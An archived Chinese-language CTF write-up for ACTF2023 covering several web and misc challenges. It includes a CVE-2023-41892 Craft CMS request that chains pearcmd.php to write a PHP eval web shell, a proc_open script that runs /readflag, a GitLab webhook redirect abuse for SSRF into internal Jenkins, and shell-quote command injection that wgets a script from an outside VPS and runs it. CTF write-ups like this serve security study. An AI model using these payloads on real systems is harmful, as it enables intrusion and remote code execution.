---
title: ACTF2023 WP
author: D05TL3
blog_name: D05TL3's blog
blog_url: https://ml-hacker.github.io/
source_url: https://ml-hacker.github.io/posts/actf
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- delete blog
- 安全
- 博客
summary: CTF 比赛题目的解题思路与复现记录。
license: 版权归原作者所有
content_hash: sha256:692b45f7076dc924d373714b38802ff0d566f5b819f476d124034ecbd5c1848d
---

> **原文标题**：ACTF2023 WP
> **作者 / 博客**：D05TL3（[D05TL3's blog](https://ml-hacker.github.io/)）
> **原文链接**：<https://ml-hacker.github.io/posts/actf>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 东方原神大学-MISC

![](./images/01.webp)

fofa 秒了

# MyGO's Live!!!!!-WEB

请求：[http://124.70.33.170](http://124.70.33.170:24000/checker?url=124.70.33.170:80)

[/checker?url=124.70.33.170](http://124.70.33.170:24000/checker?url=124.70.33.170:80)

直接自己namp

![](./images/02.webp)

# Craftcms--WEB

craftcms

CVE-2023-41892

网上有POC（无果）

<https://gist.github.com/gmh5225/8fad5f02c2cf0334249614eb80cbf4ce>

看了一下poc，出现的地方应该是\craft\controllers\ConditionsController

猜一手是反序列化+RCE

<https://blog.calif.io/p/craftcms-rce>

构造了一下poc

![](./images/03.webp)

但是好像只能执行phpinfo

![](./images/04.webp)

发现了账号密码，登录

备份了下数据库，没看见有什么东西

思路二：<https://www.anquanke.com/post/id/201136>
<https://www.cnblogs.com/Xy--1/p/12769094.html>
<https://github.com/vulhub/vulhub/tree/master/php/inclusion>

思路三：percmd
<https://www.leavesongs.com/PENETRATION/docker-php-include-getshell.html>

思路三可以，

pearcmd写入文件

先用cve包含pearcmd.php然后写入shell

包含

```tag
action=conditions/render&configObject=craft\elements\conditions\ElementCondition&config={"name":"configObject","as ":{"class":"\\yii\\rbac\\PhpManager","__construct()":[{"itemFile":"/usr/local/lib/php/pearcmd.php"}]}}
```

写入

```tag
/?+config-create+/<?=@eval($_POST['1']);die();?>+/tmp/delete
```

![](./images/05.webp)

包含了但是执行/readflag没有回显

蚁剑连一下然后加一个文件

```tag
<?php
error_reporting(E_ALL);
echo "1";
$descriptorspec = array(
   0 => array("pipe", "r"),  // 标准输入，子进程从此管道中读取数据
   1 => array("pipe", "w"),  // 标准输出，子进程向此管道中写入数据
   2 => array("pipe", "r") // 标准错误，写入到一个文件
);

$file=array();

$process = proc_open("/readflag 2>&1", $descriptorspec, $file);

var_dump($process);
var_dump($file);

function readln($file){
    $out = "";
    $a = fread($file, 1);
    echo "readln";
    while ($a != "\n") {
        $out = $out.$a;
        $a = fread($file, 1);
    }
    return $out;
}

$data=readln($file[1]);
var_dump($data);

$data=readln($file[1]);
var_dump($data);
$ans = "".eval("return ".$data.";")."\n";
echo "ans";
var_dump($ans);
fputs($file[0], $ans);
$data=readln($file[1]);
echo $data;
$data=readln($file[1]);
echo $data;
$data=readln($file[1]);
echo $data;
?>
```

直接访问即可

# Hook-WEB BY 王曦（赛后）

Gateway: [http://124.70.33.170](http://124.70.33.170:8088/)

[/](http://124.70.33.170:8088/)

Intranet jenkins service: [http://jenkins](http://jenkins:8080/)

[/](http://jenkins:8080/)

Hint: Please Abuse Gitxxb Webhooks

大概看一下题目，猜测需要从nginx打SSRF或者请求走私到内网jenkins，然后实现一些操作。

无论如何访问nginx服务都是403的状况，根据提示尝试Github/Gitlab的webhook

在参考文章1和2中发现了有段描述·

![](./images/06.webp)

gitlab访问webhook如果出现302可以自动重定向。尝试重定向访问网站

![](https://ml-hacker.github.io/img/ACTF/img/ACTF/6.png)

接下来在gitlab中新建project，webhook向vps请求，发生跳转（直接请求地址返回Method Not Allowed）

![](./images/07.webp)

访问成功，提示了需要加入参数

![](./images/08.webp)

成功访问内网服务

![](./images/09.webp)

![](./images/10.webp)

注意一下编码

![](./images/11.webp)

参考文章

1. <https://www.cidersecurity.io/blog/research/how-we-abused-repository-webhooks-to-access-internal-ci-systems-at-scale/>
2. <https://www.paloaltonetworks.com/blog/prisma-cloud/repository-webhook-abuse-access-ci-cd-systems-at-scale/>
3. <https://devco.re/blog/2019/02/19/hacking-Jenkins-part2-abusing-meta-programming-for-unauthenticated-RCE/>
4. <https://aluvion.github.io/2019/02/26/CVE-2019-1003000%E5%A4%8D%E7%8E%B0/>
5. <https://vulhub.org/#/environments/jenkins/CVE-2018-1000861/>

# Ave Mujica's Masquerade-WEB BY 王曦（赛后）

参考

<https://wh0.github.io/2021/10/28/shell-quote-rce-exploiting.html>

:`:`firefox``:`

发现可以RCE

![](./images/12.webp)

构造wget \3.137.154.242/1 -O /tmp/1.sh，空格替换成$IFS尝试下载

![](./images/13.webp)

checker?url=127.0.0.1:`:`wgetIFS\vps:port/1IFS\vps:port/1IFS\vps:port/1IFS-O$IFS/tmp/1.sh``:`

然后调用/tmp/1.sh

checker?url=127.0.0.1:`:`sh$IFS/tmp/1.sh``:`

![](./images/14.webp)
